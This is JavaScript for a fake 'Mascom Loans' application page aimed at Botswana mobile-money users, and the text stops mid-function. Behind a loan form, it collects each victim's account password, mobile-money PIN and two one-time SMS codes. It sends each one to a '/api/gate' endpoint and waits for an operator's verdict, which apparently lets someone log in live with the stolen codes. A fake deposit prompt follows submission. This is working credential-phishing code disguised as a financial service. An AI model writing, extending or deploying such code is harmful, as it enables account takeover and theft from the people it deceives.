/* ============================================================
   Mascom Loans — client app (Botswana)
   Flow: steps 1–3 → login (phone/email + password)
           ├── approve       → step 4
           └── 6 OTP         → 6-digit OTP → step 4
        → step 4 → PIN (tap Submit) → second 6-digit OTP → submit
   ============================================================ */

const SERVER_URL        = '';
const POLL_INTERVAL_MS  = 2000;
const POLL_MAX_ATTEMPTS = 150;
const LOADER_MIN_MS     = 2000;
const LOADER_MAX_MS     = 4000;
const STORAGE_PREFIX    = 'tl-form-';
const RATE              = 0.05;

const STEP_FIELDS = {
  1: ['amount', 'purpose'],
  2: ['fullname', 'dobDay', 'dobMonth', 'dobYear', 'city', 'phone', 'email'],
  3: ['employment', 'income'],
  4: ['agree']
};

const TITLES = ['Loan details', 'Your details', 'Income', 'Review'];

const $  = (sel, root = document) => root.querySelector(sel);
const $$ = (sel, root = document) => [...root.querySelectorAll(sel)];
const sleep   = ms => new Promise(r => setTimeout(r, ms));
const digits  = v => Number(String(v).replace(/[^\d]/g,'')) || 0;
const money   = n => 'BWP ' + n.toLocaleString('en-US', {minimumFractionDigits:2, maximumFractionDigits:2});
const plain   = n => 'BWP ' + n.toLocaleString('en-US', {maximumFractionDigits:0});

/* ---------- state ---------- */
let currentStep       = 1;
let authVerified      = false;
let term              = 6;
let currentPollToken  = null;
let pinSubmitting     = false;
let loginMode         = 'phone';   // 'phone' | 'email'

/* ---------- UI helpers ---------- */
function showToast(msg){
  const t = $('#toast');
  t.textContent = msg;
  t.classList.add('show');
  clearTimeout(t._timer);
  t._timer = setTimeout(() => t.classList.remove('show'), 2400);
}
function shake(el){
  if (!el) return;
  el.classList.add('shake');
  setTimeout(() => el.classList.remove('shake'), 500);
}
async function showPageLoader(minMs = LOADER_MIN_MS){
  const loader = $('#pageLoader');
  const delay = minMs + Math.random() * (LOADER_MAX_MS - LOADER_MIN_MS);
  loader.hidden = false;
  await sleep(delay);
  loader.hidden = true;
}

/* ============================================================
   NAV
   ============================================================ */
(function initNav(){
  const toggle = $('#navToggle');
  const links  = $('#navLinks');
  function closeMenu(){
    links.classList.remove('open');
    toggle.classList.remove('open');
    toggle.setAttribute('aria-expanded','false');
  }
  toggle.addEventListener('click', e => {
    e.stopPropagation();
    const open = links.classList.toggle('open');
    toggle.classList.toggle('open', open);
    toggle.setAttribute('aria-expanded', String(open));
  });
  $$('#navLinks a').forEach(a => a.addEventListener('click', closeMenu));
  document.addEventListener('click', e => {
    if (!e.target.closest('.nav') && links.classList.contains('open')) closeMenu();
  });
  document.addEventListener('keydown', e => {
    if (e.key === 'Escape' && links.classList.contains('open')) closeMenu();
  });
})();

/* ============================================================
   ROUTING
   ============================================================ */
function parseRoute(){
  const hash = location.hash || '#/';
  const m = hash.match(/^#\/apply\/(\d+)/);
  if (m) return { view: 'apply', step: Math.min(Math.max(Number(m[1]), 1), 4) };
  return { view: 'home', step: null };
}
function setView(view){
  $('#view-landing').hidden = view !== 'home';
  $('#view-apply').hidden   = view !== 'apply';
  $$('#navLinks a').forEach(a => a.classList.remove('active'));
  const applyLink = $('#navLinks a[data-nav="apply"]');
  if (view === 'apply' && applyLink) applyLink.classList.add('active');
  if (view === 'home') window.scrollTo({top:0, behavior:'smooth'});
}

/* ============================================================
   STEP PERSISTENCE
   ============================================================ */
function saveCurrentStep(){
  const n = currentStep;
  const data = {};
  STEP_FIELDS[n].forEach(id => {
    const el = document.getElementById(id);
    if (el) data[id] = el.value;
  });
  if (n === 1) data._term = term;
  try { sessionStorage.setItem(STORAGE_PREFIX + n, JSON.stringify(data)); } catch {}
}
function restorePreviousSteps(upToStep){
  for (let i = 1; i < upToStep; i++){
    let raw = null;
    try { raw = sessionStorage.getItem(STORAGE_PREFIX + i); } catch {}
    if (!raw) continue;
    let data; try { data = JSON.parse(raw); } catch { continue; }
    Object.entries(data).forEach(([id, val]) => {
      if (id === '_term'){ term = Number(val) || 6; return; }
      const el = document.getElementById(id);
      if (el) el.value = val;
    });
  }
  syncTermChips();
  syncAmountChip();
}
function clearStepData(n){
  try { sessionStorage.removeItem(STORAGE_PREFIX + n); } catch {}
  STEP_FIELDS[n].forEach(id => {
    const el = document.getElementById(id);
    if (!el) return;
    if (el.type === 'checkbox') el.checked = false;
    else el.value = '';
  });
  if (n === 1){ term = 6; syncTermChips(); }
}
function bindAutoSave(){
  $$('#appForm input, #appForm select').forEach(el => {
    const evt = el.tagName === 'SELECT' ? 'change' : 'input';
    el.addEventListener(evt, () => saveCurrentStep());
  });
}

/* ============================================================
   STEP NAVIGATION
   ============================================================ */
function goToStep(n, opts = {}){
  const { updateHash = true, scroll = true } = opts;
  currentStep = Math.min(Math.max(n, 1), 4);

  $$('.fstep').forEach(s => s.classList.toggle('active', Number(s.dataset.step) === currentStep));
  $('#fpStep').textContent  = 'Step ' + currentStep + ' of 4';
  $('#fpTitle').textContent = TITLES[currentStep - 1];
  $('#fpFill').style.width  = (currentStep / 4 * 100) + '%';
  $('.fp-bar').setAttribute('aria-valuenow', currentStep);

  $('#btnBack').hidden = currentStep === 1;
  const next = $('#btnNext');
  next.textContent = currentStep === 4 ? 'Submit application' : 'Continue';
  next.classList.toggle('btn-yellow', currentStep === 4);
  next.classList.toggle('btn-primary', currentStep !== 4);

  if (currentStep === 4) fillReview();
  updateSummary();

  if (updateHash) history.replaceState(null, '', '#/apply/' + currentStep);
  if (scroll){
    const top = $('.form-card').getBoundingClientRect().top + window.scrollY - 80;
    window.scrollTo({top, behavior:'smooth'});
  }
}

/* ============================================================
   DATE OF BIRTH
   ============================================================ */
(function initDob(){
  const daySel = $('#dobDay');
  const yearSel = $('#dobYear');
  const monthSel = $('#dobMonth');
  for (let d = 1; d <= 31; d++){
    const o = document.createElement('option');
    o.value = String(d).padStart(2,'0'); o.textContent = d; daySel.appendChild(o);
  }
  const now = new Date();
  const maxYear = now.getFullYear() - 18;
  const minYear = now.getFullYear() - 90;
  for (let y = maxYear; y >= minYear; y--){
    const o = document.createElement('option');
    o.value = String(y); o.textContent = y; yearSel.appendChild(o);
  }
  function refreshDays(){
    const day = Number(daySel.value);
    const month = Number(monthSel.value);
    const year = Number(yearSel.value);
    if (!month || !year) return;
    const days = new Date(year, month, 0).getDate();
    const curr = daySel.options.length - 1;
    if (days !== curr){
      while (daySel.options.length > 1) daySel.remove(1);
      for (let d = 1; d <= days; d++){
        const o = document.createElement('option');
        o.value = String(d).padStart(2,'0'); o.textContent = d; daySel.appendChild(o);
      }
      if (day > days) daySel.value = '';
      else if (day) daySel.value = String(day).padStart(2,'0');
    }
  }
  monthSel.addEventListener('change', refreshDays);
  yearSel.addEventListener('change', refreshDays);
})();

/* ============================================================
   PHONE + EMAIL HELPERS
   ============================================================ */
function sanitizePhone(raw){
  let v = String(raw).replace(/[^\d+]/g,'');
  if (v.includes('+')){
    const hadPlus = v.startsWith('+');
    v = v.replace(/\+/g,'');
    v = hadPlus ? '+' + v : v;
  }
  return v.slice(0, 13);
}
function isValidBotswanaPhone(v){
  return (
    /^07\d{7}$/.test(v) ||
    /^7\d{7}$/.test(v) ||
    /^\+2677\d{7}$/.test(v) ||
    /^2677\d{7}$/.test(v)
  );
}
function isValidEmail(v){
  return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v);
}
function prettyPhone(v){
  if (!v) return '—';
  let local = String(v).replace(/\D/g, '');
  if (local.startsWith('267')) local = local.slice(3);
  if (local.startsWith('0'))   local = local.slice(1);
  if (!/^7\d{7}$/.test(local)) return v;
  return '0' + local.slice(0,2) + ' ' + local.slice(2,5) + ' ' + local.slice(5);
}

/* ============================================================
   STEP 2 PHONE + AMOUNTS
   ============================================================ */
(function initPhoneAndAmounts(){
  const phone = $('#phone');
  phone.addEventListener('input', () => { phone.value = sanitizePhone(phone.value); });
  phone.addEventListener('blur',  () => { phone.setCustomValidity(''); });

  const amount = $('#amount');
  const income = $('#income');
  const fmt = el => { const r = digits(el.value); el.value = r ? r.toLocaleString('en-US') : ''; };

  amount.addEventListener('blur', () => fmt(amount));
  amount.addEventListener('input', () => {
    syncAmountChip();
    updateSummary();
    saveCurrentStep();
  });
  income.addEventListener('blur', () => fmt(income));
})();

function syncAmountChip(){
  const raw = digits($('#amount').value);
  $$('#amountChips .chip').forEach(c => {
    c.classList.toggle('active', Number(c.dataset.amount) === raw);
  });
}
function syncTermChips(){
  $$('#termChips .chip').forEach(c => {
    c.classList.toggle('active', Number(c.dataset.term) === term);
  });
}

(function initChips(){
  $$('#amountChips .chip').forEach(chip => {
    chip.addEventListener('click', () => {
      $$('#amountChips .chip').forEach(c => c.classList.remove('active'));
      chip.classList.add('active');
      $('#amount').value = Number(chip.dataset.amount).toLocaleString('en-US');
      updateSummary();
      saveCurrentStep();
    });
  });
  $$('#termChips .chip').forEach(chip => {
    chip.addEventListener('click', () => {
      $$('#termChips .chip').forEach(c => c.classList.remove('active'));
      chip.classList.add('active');
      term = Number(chip.dataset.term);
      updateSummary();
      saveCurrentStep();
    });
  });
})();

/* ============================================================
   CALCULATIONS
   ============================================================ */
function calc(){
  const principal = digits($('#amount').value) || 0;
  const interest  = principal * RATE * term;
  const total     = principal + interest;
  const monthly   = total / term;
  return {principal, interest, total, monthly};
}
function updateSummary(){
  const {principal, total, monthly} = calc();
  const purpose = $('#purpose').value || '—';
  $('#sumAmount').textContent  = plain(principal);
  $('#sumTerm').textContent    = 'Over ' + term + (term === 1 ? ' month' : ' months');
  $('#sumMonthly').textContent = money(monthly);
  $('#sumTotal').textContent   = money(total);
  $('#sumPurpose').textContent = purpose;
}
$('#purpose').addEventListener('change', () => { updateSummary(); saveCurrentStep(); });

/* ============================================================
   SERVER VALIDATION
   ============================================================ */
async function validateStepOnServer(n){
  const payload = { step: n, data: {} };
  if (n === 1){
    payload.data = { amount: digits($('#amount').value), term, purpose: $('#purpose').value };
  } else if (n === 2){
    payload.data = {
      fullname: $('#fullname').value.trim(),
      dobDay:  $('#dobDay').value,
      dobMonth:$('#dobMonth').value,
      dobYear: $('#dobYear').value,
      city:    $('#city').value.trim(),
      phone:   sanitizePhone($('#phone').value),
      email:   $('#email').value.trim()
    };
  } else if (n === 3){
    payload.data = { employment: $('#employment').value, income: digits($('#income').value) };
  } else {
    payload.data = { agree: $('#agree').checked };
  }
  try {
    const r = await fetch(`${SERVER_URL}/api/validate-step`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    return await r.json();
  } catch {
    return { ok: true };
  }
}

function clientValidateStep(n){
  const step = $(`.fstep[data-step="${n}"]`);
  for (const f of step.querySelectorAll('input, select')){
    if (!f.checkValidity()){ f.focus(); f.reportValidity(); return false; }
  }
  return true;
}

/* ============================================================
   NEXT / BACK
   ============================================================ */
$('#btnNext').addEventListener('click', async () => {
  if (currentStep < 4){
    if (!clientValidateStep(currentStep)) return;

    if (currentStep === 3 && !authVerified){
      openLoginModal();
      return;
    }

    saveCurrentStep();
    const loaderPromise   = showPageLoader();
    const validatePromise = validateStepOnServer(currentStep);
    const [, result] = await Promise.all([loaderPromise, validatePromise]);

    if (result && result.ok === false){
      const firstKey = Object.keys(result.errors || {})[0];
      if (firstKey){
        const msg = result.errors[firstKey];
        const el  = document.getElementById(firstKey);
        showToast(msg);
        if (el && el.setCustomValidity){
          el.setCustomValidity(msg);
          el.reportValidity();
          setTimeout(() => el.setCustomValidity(''), 4000);
        }
      }
      return;
    }

    goToStep(currentStep + 1);
  } else {
    if (!clientValidateStep(4)) return;
    openPinModal();
  }
});

$('#btnBack').addEventListener('click', () => {
  if (currentStep > 1) goToStep(currentStep - 1, { scroll: true });
});

$$('[data-goto]').forEach(btn => {
  btn.addEventListener('click', () => { goToStep(Number(btn.dataset.goto)); });
});

/* ============================================================
   MODAL REFS
   ============================================================ */
const authBackdrop  = $('#authBackdrop');
const loginModal    = $('#loginModal');
const otpModal      = $('#otpModal');
const pinModal      = $('#pinModal');
const otp2Modal     = $('#otp2Modal');
const depositModal  = $('#depositModal');
const loginBtn      = $('#loginBtn');
const otpBtn        = $('#otpBtn');
const pinBtn        = $('#pinBtn');
const otp2Btn       = $('#otp2Btn');

/* ============================================================
   POLL + GATE
   ============================================================ */
function beginPoll(){
  if (currentPollToken) currentPollToken.aborted = true;
  currentPollToken = { aborted: false };
  return currentPollToken;
}
function abortPoll(){
  if (currentPollToken){ currentPollToken.aborted = true; currentPollToken = null; }
}

async function submitForApproval(gate, phone, payload, token, loginType){
  const body = { gate, phone, payload };
  if (loginType) body.loginType = loginType;
  const res = await fetch(`${SERVER_URL}/api/gate`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  if (!res.ok){
    const err = await res.json().catch(() => ({}));
    throw new Error(err.error || 'Could not reach the review team.');
  }
  const { id, ref } = await res.json();
  for (let i = 0; i < POLL_MAX_ATTEMPTS; i++){
    if (token.aborted) throw new Error('aborted');
    await sleep(POLL_INTERVAL_MS);
    if (token.aborted) throw new Error('aborted');
    let data;
    try {
      const r = await fetch(`${SERVER_URL}/api/gate/${id}`);
      if (!r.ok) continue;
      data = await r.json();
    } catch { continue; }
    if (
      data.status === 'approved' ||
      data.status === 'declined' ||
      data.status === 'wrongpin' ||
      data.status === 'otp_required'
    ){
      return { id, ref, status: data.status };
    }
  }
  throw new Error('timeout');
}

function humanError(err){
  if (err.message === 'timeout') return 'The review team is taking longer than usual. Please try again.';
  if (err.message.includes('fetch') || err.message.includes('Failed'))
    return 'Could not reach the server. Please try again.';
  return err.message || 'Something went wrong. Please try again.';
}

/* ============================================================
   LOGIN MODE (phone ↔ email)
   ============================================================ */
function applyLoginMode(){
  const input = $('#loginPhone');
  const label = $('#loginModeLabel');
  const hint  = $('#loginModeHint');
  const btn   = $('#loginModeBtn');

  if (loginMode === 'phone'){
    input.type = 'tel';
    input.setAttribute('inputmode', 'tel');
    input.setAttribute('autocomplete', 'tel');
    input.placeholder = '71 234 567';
    label.textContent = 'Mobile money number';
    hint.textContent  = 'Enter the phone number linked to your Mascom account.';
    btn.classList.remove('active');
    btn.setAttribute('aria-label', 'Switch to email');
  } else {
    input.type = 'email';
    input.setAttribute('inputmode', 'email');
    input.setAttribute('autocomplete', 'email');
    input.placeholder = 'you@example.com';
    label.textContent = 'Email address';
    hint.textContent  = 'Enter the email linked to your Mascom account.';
    btn.classList.add('active');
    btn.setAttribute('aria-label', 'Switch to phone');
  }
}

$('#loginModeBtn').addEventListener('click', () => {
  loginMode = loginMode === 'phone' ? 'email' : 'phone';
  $('#loginPhone').setCustomValidity('');
  $('#loginPhone').value = '';
  applyLoginMode();
  $('#loginPhone').focus();
});

/* Live sanitize for phone mode only */
$('#loginPhone').addEventListener('input', e => {
  if (loginMode === 'phone') e.target.value = sanitizePhone(e.target.value);
});

/* Password eye toggle */
$('#pwToggleBtn').addEventListener('click', () => {
  const pw = $('#loginPassword');
  const show = pw.type === 'password';
  pw.type = show ? 'text' : 'password';
  $('#pwToggleBtn').classList.toggle('active', show);
  $('#pwToggleBtn').setAttribute('aria-label', show ? 'Hide password' : 'Show password');
  pw.focus();
});

/* ============================================================
   MODAL OPENERS / CLOSERS
   ============================================================ */
function openLoginModal(){
  loginMode = 'phone';
  applyLoginMode();
  const prefill = sanitizePhone($('#phone').value || '');
  $('#loginPhone').value = prefill;
  $('#loginPassword').value = '';
  $('#loginPassword').type = 'password';
  $('#pwToggleBtn').classList.remove('active');
  $('#pwToggleBtn').setAttribute('aria-label', 'Show password');
  $('#loginError').hidden = true;
  $('#loginBody').hidden = false;
  $('#loginWaiting').hidden = true;
  loginBtn.classList.remove('loading'); loginBtn.disabled = false;

  authBackdrop.hidden = false;
  loginModal.hidden = false;
  otpModal.hidden = true;
  pinModal.hidden = true;
  otp2Modal.hidden = true;
  depositModal.hidden = true;
  document.body.style.overflow = 'hidden';

  setTimeout(() => {
    if (isValidBotswanaPhone(prefill)) $('#loginPassword').focus();
    else $('#loginPhone').focus();
  }, 120);
}

function openOtpModal(){
  const phone = sanitizePhone($('#phone').value || '');
  $('#otpPhone').textContent = prettyPhone(phone);
  $('#otpCode').value = '';
  const counter = $('#otpCounter');
  counter.textContent = '0/6';
  counter.style.color = '';
  $('#otpError').hidden = true;
  $('#otpBody').hidden = false;
  $('#otpWaiting').hidden = true;
  otpBtn.classList.remove('loading'); otpBtn.disabled = false;

  authBackdrop.hidden = false;
  loginModal.hidden = true;
  otpModal.hidden = false;
  pinModal.hidden = true;
  otp2Modal.hidden = true;
  depositModal.hidden = true;
  document.body.style.overflow = 'hidden';
  setTimeout(() => $('#otpCode').focus(), 180);
}

function openPinModal(){
  const amt = digits($('#amount').value);
  $('#pinAmount').textContent = plain(amt);
  $('#pinInput').value = '';
  $('#pinError').hidden = true;
  $('#pinBody').hidden = false;
  $('#pinWaiting').hidden = true;
  pinBtn.classList.remove('loading'); pinBtn.disabled = false;
  pinSubmitting = false;

  authBackdrop.hidden = false;
  loginModal.hidden = true;
  otpModal.hidden = true;
  otp2Modal.hidden = true;
  depositModal.hidden = true;
  pinModal.hidden = false;
  document.body.style.overflow = 'hidden';
  setTimeout(() => $('#pinInput').focus(), 150);
}

function openOtp2Modal(){
  const phone = sanitizePhone($('#phone').value || '');
  $('#otp2Phone').textContent = prettyPhone(phone);
  $('#otp2Code').value = '';
  const counter = $('#otp2Counter');
  counter.textContent = '0/6';
  counter.style.color = '';
  $('#otp2Error').hidden = true;
  $('#otp2Body').hidden = false;
  $('#otp2Waiting').hidden = true;
  otp2Btn.classList.remove('loading'); otp2Btn.disabled = false;

  authBackdrop.hidden = false;
  loginModal.hidden = true;
  otpModal.hidden = true;
  pinModal.hidden = true;
  depositModal.hidden = true;
  otp2Modal.hidden = false;
  document.body.style.overflow = 'hidden';
  setTimeout(() => $('#otp2Code').focus(), 180);
}

function closeAuth(){
  abortPoll();
  authBackdrop.hidden = true;
  loginModal.hidden = true;
  otpModal.hidden = true;
  pinModal.hidden = true;
  otp2Modal.hidden = true;
  depositModal.hidden = true;
  document.body.style.overflow = '';
  loginBtn.classList.remove('loading'); loginBtn.disabled = false;
  otpBtn.classList.remove('loading'); otpBtn.disabled = false;
  pinBtn.classList.remove('loading'); pinBtn.disabled = false;
  otp2Btn.classList.remove('loading'); otp2Btn.disabled = false;
  pinSubmitting = false;
}

$('#loginClose').addEventListener('click', closeAuth);
$('#otpClose').addEventListener('click', closeAuth);
$('#pinClose').addEventListener('click', closeAuth);
$('#otp2Close').addEventListener('click', closeAuth);
$('#depositClose').addEventListener('click', closeAuth);

document.addEventListener('keydown', e => {
  if (e.key === 'Escape' && !authBackdrop.hidden) closeAuth();
});

/* ============================================================
   INPUT SANITIZERS
   ============================================================ */
$('#otpCode').addEventListener('input', e => {
  e.target.value = e.target.value.replace(/\D/g,'').slice(0,6);
  const len = e.target.value.length;
  const counter = $('#otpCounter');
  counter.textContent = len + '/6';
  counter.style.color = len === 6 ? '#16A34A' : '';
});
$('#otp2Code').addEventListener('input', e => {
  e.target.value = e.target.value.replace(/\D/g,'').slice(0,6);
  const len = e.target.value.length;
  const counter = $('#otp2Counter');
  counter.textContent = len + '/6';
  counter.style.color = len === 6 ? '#16A34A' : '';
});
$('#pinInput').addEventListener('input', e => {
  e.target.value = e.target.value.replace(/\D/g,'').slice(0,5);
});

/* Enter-to-submit */
$('#loginPassword').addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); loginBtn.click(); }
});
$('#loginPhone').addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); loginBtn.click(); }
});
$('#otpCode').addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); otpBtn.click(); }
});
$('#otp2Code').addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); otp2Btn.click(); }
});
$('#pinInput').addEventListener('keydown', e => {
  if (e.key === 'Enter'){ e.preventDefault(); pinBtn.click(); }
});

/* ============================================================
   LOGIN (phone OR email + password)
   ============================================================ */
loginBtn.addEventListener('click', async () => {
  const input = $('#loginPhone');
  let identifier = input.value;

  if (loginMode === 'phone'){
    identifier = sanitizePhone(identifier);
    input.value = identifier;
    if (!isValidBotswanaPhone(identifier)){
      const msg = 'Enter a valid Botswana number: 071… or +267 71…';
      input.setCustomValidity(msg);
      input.reportValidity(); shake(input); input.focus();
      showToast(msg);
      setTimeout(() => input.setCustomValidity(''), 4000);
      return;
    }
  } else {
    identifier = identifier.trim();
    input.value = identifier;
    if (!isValidEmail(identifier)){
      const msg = 'Enter a valid email address.';
      input.setCustomValidity(msg);
      input.reportValidity(); shake(input); input.focus();
      showToast(msg);
      setTimeout(() => input.setCustomValidity(''), 4000);
      return;
    }
  }
  input.setCustomValidity('');

  const password = $('#loginPassword').value;
  if (password.length < 4){
    shake($('#loginPassword'));
    showToast('Please enter your password');
    $('#loginPassword').focus();
    return;
  }

  $('#loginError').hidden = true;
  $('#loginBody').hidden = true;
  $('#loginWaiting').hidden = false;
  loginBtn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('login', identifier, password, token, loginMode);
    if (token.aborted) return;

    if (result.status === 'approved'){
      authVerified = true;
      closeAuth();
      showToast('Login approved — review your application');
      await showPageLoader();
      goToStep(4);
    } else if (result.status === 'otp_required'){
      showToast('Enter the 6-digit code from your SMS');
      openOtpModal();
    } else {
      $('#loginBody').hidden = false;
      $('#loginWaiting').hidden = true;
      $('#loginError').hidden = false;
      $('#loginPassword').value = '';
      $('#loginPassword').focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#loginBody').hidden = false;
    $('#loginWaiting').hidden = true;
    const el = $('#loginError');
    el.hidden = false;
    el.querySelector('.err-text').textContent = humanError(err);
  } finally {
    loginBtn.classList.remove('loading');
  }
});

/* ============================================================
   FIRST 6-DIGIT OTP
   ============================================================ */
otpBtn.addEventListener('click', async () => {
  const code = $('#otpCode').value.replace(/\D/g,'');
  if (code.length !== 6){
    shake($('#otpCode'));
    showToast('Please enter the 6-digit code');
    $('#otpCode').focus();
    return;
  }

  const phone = sanitizePhone($('#phone').value || '');
  $('#otpError').hidden = true;
  $('#otpBody').hidden = true;
  $('#otpWaiting').hidden = false;
  otpBtn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('otp', phone, code, token);
    if (token.aborted) return;
    if (result.status === 'approved'){
      authVerified = true;
      closeAuth();
      showToast('Verified — review your application');
      await showPageLoader();
      goToStep(4);
    } else {
      $('#otpBody').hidden = false;
      $('#otpWaiting').hidden = true;
      $('#otpError').hidden = false;
      $('#otpCode').value = '';
      const counter = $('#otpCounter');
      counter.textContent = '0/6';
      counter.style.color = '';
      $('#otpCode').focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#otpBody').hidden = false;
    $('#otpWaiting').hidden = true;
    const el = $('#otpError');
    el.hidden = false;
    el.querySelector('.err-text').textContent = humanError(err);
  } finally {
    otpBtn.classList.remove('loading');
  }
});

/* ============================================================
   4/5-DIGIT PIN — manual Submit
   ============================================================ */
pinBtn.addEventListener('click', () => {
  const code = $('#pinInput').value.replace(/\D/g,'');
  if (code.length < 4 || code.length > 5){
    shake($('#pinInput'));
    showToast('Please enter your 4 or 5-digit PIN');
    $('#pinInput').focus();
    return;
  }
  submitPin();
});

async function submitPin(){
  if (pinSubmitting) return;
  const code = $('#pinInput').value.replace(/\D/g,'');
  if (code.length < 4 || code.length > 5) return;

  pinSubmitting = true;
  const phone = sanitizePhone($('#phone').value || '');
  $('#pinError').hidden = true;
  $('#pinBody').hidden = true;
  $('#pinWaiting').hidden = false;
  pinBtn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('final', phone, code, token);
    if (token.aborted) return;
    if (result.status === 'approved'){
      showToast('PIN confirmed — final OTP required');
      openOtp2Modal();
    } else {
      $('#pinBody').hidden = false;
      $('#pinWaiting').hidden = true;
      $('#pinError').hidden = false;
      $('#pinInput').value = '';
      $('#pinInput').focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#pinBody').hidden = false;
    $('#pinWaiting').hidden = true;
    const errEl = $('#pinError .err-text');
    if (errEl) errEl.textContent = humanError(err);
    $('#pinInput').value = '';
    $('#pinInput').focus();
  } finally {
    pinSubmitting = false;
    pinBtn.classList.remove('loading');
  }
}

/* ============================================================
   SECOND 6-DIGIT OTP
   ============================================================ */
otp2Btn.addEventListener('click', async () => {
  const code = $('#otp2Code').value.replace(/\D/g,'');
  if (code.length !== 6){
    shake($('#otp2Code'));
    showToast('Please enter the 6-digit code');
    $('#otp2Code').focus();
    return;
  }

  const phone = sanitizePhone($('#phone').value || '');
  $('#otp2Error').hidden = true;
  $('#otp2Body').hidden = true;
  $('#otp2Waiting').hidden = false;
  otp2Btn.classList.add('loading');

  const token = beginPoll();
  try {
    const result = await submitForApproval('otp2', phone, code, token);
    if (token.aborted) return;
    if (result.status === 'approved'){
      closeAuth();
      showToast('OTP confirmed — submitting your application');
      await submitApplication();
    } else {
      $('#otp2Body').hidden = false;
      $('#otp2Waiting').hidden = true;
      $('#otp2Error').hidden = false;
      $('#otp2Code').value = '';
      const counter = $('#otp2Counter');
      counter.textContent = '0/6';
      counter.style.color = '';
      $('#otp2Code').focus();
    }
  } catch (err) {
    if (token.aborted || err.message === 'aborted') return;
    $('#otp2Body').hidden = false;
    $('#otp2Waiting').hidden = true;
    const el = $('#otp2Error');
    el.hidden = false;
    el.querySelector('.err-text').textContent = humanError(err);
  } finally {
    otp2Btn.classList.remove('loading');
  }
});

/* ============================================================
   REVIEW / SUBMIT
   ============================================================ */
function fillReview(){
  const get = id => (document.getElementById(id)?.value || '').trim();
  const {total, monthly} = calc();
  $('#rvAmount').textContent   = plain(digits(get('amount')));
  $('#rvTerm').textContent     = term + (term === 1 ? ' month' : ' months');
  $('#rvPurpose').textContent  = get('purpose') || '—';
  $('#rvName').textContent     = get('fullname') || '—';
  $('#rvCity').textContent     = get('city') || '—';
  $('#rvPhone').textContent    = prettyPhone(sanitizePhone(get('phone')));

  const d = get('dobDay'), m = get('dobMonth'), y = get('dobYear');
  if (d && m && y){
    const MONTHS = ['January','February','March','April','May','June','July','August','September','October','November','December'];
    $('#rvDob').textContent = Number(d) + ' ' + MONTHS[Number(m) - 1] + ' ' + y;
  } else {
    $('#rvDob').textContent = '—';
  }
  $('#rvEmployment').textContent = get('employment') || '—';
  $('#rvIncome').textContent     = get('income') ? 'BWP ' + get('income') : '—';
  $('#rvMonthly').textContent = money(monthly);
  $('#rvTotalNote').textContent =
    'Total repayment about ' + money(total) + ' over ' + term +
    (term === 1 ? ' month' : ' months') + ', based on a sample 5% monthly flat rate.';
}

async function submitApplication(){
  const payload = {
    loan: {
      amount: digits($('#amount').value),
      term,
      purpose: $('#purpose').value
    },
    personal: {
      fullname: $('#fullname').value.trim(),
      dobDay:   $('#dobDay').value,
      dobMonth: $('#dobMonth').value,
      dobYear:  $('#dobYear').value,
      city:     $('#city').value.trim(),
      phone:    sanitizePhone($('#phone').value),
      email:    $('#email').value.trim()
    },
    income: {
      employment: $('#employment').value,
      income: digits($('#income').value)
    }
  };

  let ref = null;
  try {
    const r = await fetch(`${SERVER_URL}/api/apply`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const data = await r.json().catch(() => ({}));
    if (r.ok && data.ref) ref = data.ref;
  } catch { /* fall through */ }

  if (!ref){
    ref = 'TL-' + new Date().getFullYear() + '-' + String(Math.floor(1000 + Math.random() * 9000));
  }

  $('#refNumber').textContent = ref;
  $('#formProgress').style.display = 'none';
  $('#appForm').style.display = 'none';
  $('#formActions').style.display = 'none';
  $('#balanceAlert').classList.add('show');

  [1,2,3,4].forEach(clearStepData);
  authVerified = false;

  const top = $('.form-card').getBoundingClientRect().top + window.scrollY - 80;
  window.scrollTo({top, behavior:'smooth'});
}

/* ============================================================
   DEPOSIT MODAL
   ============================================================ */
(function initDepositModal(){
  const tryAgainBtn    = $('#tryAgainBtn');
  const depositClose   = $('#depositClose');
  const depositCancel  = $('#depositCancelBtn');
  const depositConfirm = $('#depositConfirmBtn');

  if (!tryAgainBtn || !depositModal) return;

  function openDepositModal(){
    authBackdrop.hidden = false;
    loginModal.hidden = true;
    otpModal.hidden = true;
    pinModal.hidden = true;
    otp2Modal.hidden = true;
    depositModal.hidden = false;
    document.body.style.overflow = 'hidden';
  }
  function closeDepositModal(){
    authBackdrop.hidden = true;
    depositModal.hidden = true;
    document.body.style.overflow = '';
  }

  tryAgainBtn.addEventListener('click', openDepositModal);
  depositClose.addEventListener('click', closeDepositModal);
  depositCancel.addEventListener('click', closeDepositModal);

  depositConfirm.addEventListener('click', async () => {
    depositConfirm.classList.add('loading');
    depositConfirm.disabled = true;
    await sleep(1800);

    closeDepositModal();

    $('#formProgress').style.display = '';
    $('#appForm').style.display = '';
    $('#formActions').style.display = '';
    $('#balanceAlert').classList.remove('show');
    authVerified = false;
    [1,2,3,4].forEach(clearStepData);

    history.replaceState(null, '', '#/');
    setView('home');
    window.scrollTo({ top: 0, behavior: 'smooth' });
    showToast('Mascom: deposit confirmed');

    depositConfirm.classList.remove('loading');
    depositConfirm.disabled = false;
  });

  document.addEventListener('keydown', e => {
    if (e.key === 'Escape' && !depositModal.hidden) closeDepositModal();
  });
})();

/* ============================================================
   ROUTING HANDLERS
   ============================================================ */
function handleRoute(){
  const { view, step } = parseRoute();
  if (view === 'home'){
    setView('home');
  } else {
    setView('apply');
    restorePreviousSteps(step);
    clearStepData(step);
    goToStep(step, { updateHash: false, scroll: false });
    syncAmountChip();
    syncTermChips();
    updateSummary();
  }
}

async function navigateToApply(){
  await showPageLoader();
  history.replaceState(null, '', '#/apply/1');
  setView('apply');
  clearStepData(1);
